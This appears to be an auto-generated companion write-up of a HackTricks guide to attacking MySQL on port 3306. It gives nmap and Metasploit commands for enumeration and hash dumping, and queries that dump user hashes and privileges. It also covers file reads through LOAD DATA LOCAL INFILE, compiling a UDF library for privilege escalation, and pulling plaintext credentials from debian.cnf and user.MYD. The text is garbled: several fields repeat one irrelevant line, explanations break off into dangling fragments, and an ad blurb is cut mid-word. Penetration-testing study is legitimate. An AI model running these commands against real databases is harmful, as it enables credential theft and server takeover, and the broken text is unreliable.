# 3306 - Pentesting Mysql

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FF47830608787606`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/pentesting-mysql.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-mysql.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

You can see in the docs the meaning of each privilege: https://dev.mysql.com/doc/refman/8.0/en/privileges-provided.html

## Concept

You can see in the docs the meaning of each privilege: https://dev.mysql.com/doc/refman/8.0/en/privileges-provided.html

## Objective

You can see in the docs the meaning of each privilege: https://dev.mysql.com/doc/refman/8.0/en/privileges-provided.html

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic Information
- External Enumeration
- MySQL Permissions Enumeration
- MySQL arbitrary read file by client

## Tools

nmap, sqlmap, strings, file

## Phases

### analysis: **Basic Information**

MySQL can be described as an open source Relational Database Management System (RDBMS) that is available at no cost. It operates on the Structured Query Language (SQL), enabling the management and manipulation of databases. Default port: 3306

**Expected:** 3306/tcp open  mysql

### enumeration: External Enumeration

Some of the enumeration actions require valid credentials

```bash
nmap -sV -p 3306 --script mysql-audit,mysql-databases,mysql-dump-hashes,mysql-empty-password,mysql-enum,mysql-info,mysql-query,mysql-users,mysql-variables,mysql-vuln-cve2012-2122 
msf> use auxiliary/scanner/mysql/mysql_version
msf> use auxiliary/scanner/mysql/mysql_authbypass_hashdump
msf> use auxiliary/scanner/mysql/mysql_hashdump #Creds
msf> use auxiliary/admin/mysql/mysql_enum #Creds
msf> use auxiliary/scanner/mysql/mysql_schemadump #Creds
msf> use exploit/windows/mysql/mysql_start_up #Execute commands Windows, Creds
```

### enumeration: MySQL Permissions Enumeration

You can see in the docs the meaning of each privilege: https://dev.mysql.com/doc/refman/8.0/en/privileges-provided.html

Documented artifact:
#Mysql
SHOW GRANTS [FOR user];
SHOW GRANTS;
SHOW GRANTS FOR 'root'@'localhost';
SHOW GRANTS FOR CURRENT_USER();

# Get users, permissions & hashes
SELECT * FROM mysql.user;

#From DB
select * from mysql.user where user='root'; 
## Get users with file_priv
select user,file_priv from mysql.user where file_priv='Y';
## Get users with Super_priv
select user,Super_priv from mysql.user where Super_priv='Y';

# List functions
SELECT routine_name FROM information_schema.routines WHERE routine_type = 'FUNCTION';
#@ Functions not from sys. db
SELECT routine_name FROM information_schema.routines WHERE routine_type = 'FUNCTION' AND routine_schema!='sys';

### analysis: MySQL arbitrary read file by client

Actually, when you try to load data local into a table the content of a file the MySQL or MariaDB server asks the client to read it and send the content. Then, if you can tamper a mysql client to connect to your own MySQL server, you can read arbitrary files.\ Please notice that this is the behaviour using: (Notice the "local" word)\ Because without the "local" you can get: Initial PoC: https://github.com/allyshka/Rogue-MySql-Server\ In this paper you can see a complete description of the attack

```bash
load data local infile "/etc/passwd" into table test FIELDS TERMINATED BY '\n';
```

### analysis: MySQL arbitrary read file by client (command 2)

Actually, when you try to load data local into a table the content of a file the MySQL or MariaDB server asks the client to read it and send the content. Then, if you can tamper a mysql client to connect to your own MySQL server, you can read arbitrary files.\ Please notice that this is the behaviour using: (Notice the "local" word)\ Because without the "local" you can get: Initial PoC: https://github.com/allyshka/Rogue-MySql-Server\ In this paper you can see a complete description of the attack

```bash
mysql> load data infile "/etc/passwd" into table test FIELDS TERMINATED BY '\n';

ERROR 1290 (HY000): The MySQL server is running with the --secure-file-priv option so it cannot execute this statement
```

### analysis: Mysql User

It will be very interesting if mysql is running as root:

```bash
cat /etc/mysql/mysql.conf.d/mysqld.cnf | grep -v "#" | grep "user"
systemctl status mysql 2>/dev/null | grep -o ".\{0,0\}user.\{0,50\}" | cut -d '=' -f2 | cut -d ' ' -f1
```

### privilege_escalation: Privilege Escalation via library

If the mysql server is running as root (or a different more privileged user) you can make it execute commands. For that, you need to use user defined functions. And to create a user defined you will need a library for the OS that is running mysql. The malicious library to use can be found inside sqlmap and inside metasploit by doing locate "*lib_mysqludf_sys*". The .so files are linux libraries and the .dll are the Windows ones, choose the one you need. If you don't have those libraries, you can

```bash
gcc -g -c raptor_udf2.c
gcc -g -shared -Wl,-soname,raptor_udf2.so -o raptor_udf2.so raptor_udf2.o -lc
```

### exfiltration: Extracting MySQL credentials from files

Inside _/etc/mysql/debian.cnf_ you can find the plain-text password of the user debian-sys-maint You can use these credentials to login in the mysql database. Inside the file: _/var/lib/mysql/mysql/user.MYD_ you can find all the hashes of the MySQL users (the ones that you can extract from mysql.user inside the database)_._ You can extract them doing:

```bash
cat /etc/mysql/debian.cnf
```

### exfiltration: Extracting MySQL credentials from files (command 2)

Inside _/etc/mysql/debian.cnf_ you can find the plain-text password of the user debian-sys-maint You can use these credentials to login in the mysql database. Inside the file: _/var/lib/mysql/mysql/user.MYD_ you can find all the hashes of the MySQL users (the ones that you can extract from mysql.user inside the database)_._ You can extract them doing:

```bash
grep -oaE "[-_\.\*a-Z0-9]{3,}" /var/lib/mysql/mysql/user.MYD | grep -v "mysql_native_password"
```

### analysis: HackTricks Automatic Commands

​ RootedCON is the most relevant cybersecurity event in Spain and one of the most important in Europe. With the mission of promoting technical knowledge, this congress is a boiling meeting point for technology and cybersecurity professionals in every discipline. {% embed url="https://www.rootedcon.com/" %} Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTri

Documented artifact:
Protocol_Name: MySql    #Protocol Abbreviation if there is one.
Port_Number:  3306     #Comma separated if there is more than one.
Protocol_Description: MySql     #Protocol Abbreviation Spelled out

Entry_1:
  Name: Notes
  Description: Notes for MySql
  Note: |
    MySQL is a freely available open source Relational Database Management System (RDBMS) that uses Structured Query Language (SQL).

    https://book.hacktricks.xyz/pentesting/pentesting-mysql

Entry_2:
  Name: Nmap
  Description: Nmap with MySql Scripts
  Command: nmap --script=mysql-databases.nse,mysql-empty-password.nse,mysql-enum.nse,mysql-info.nse,mysql-variables.nse,mysql-vuln-cve2012-2122.nse {IP} -p 3306

Entry_3:
  Name: MySql
  Description: Attempt to connect to mysql server
  Command: mysql -h {IP} -u {Username}@localhost
  
Entry_4:
  Name: MySql consolesless mfs enumeration
  Description: MySql enumeration without the need to run msfconsole
  Note: sourced from https://github.com/carlospolop

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/pentesting-mysql.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-mysql.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
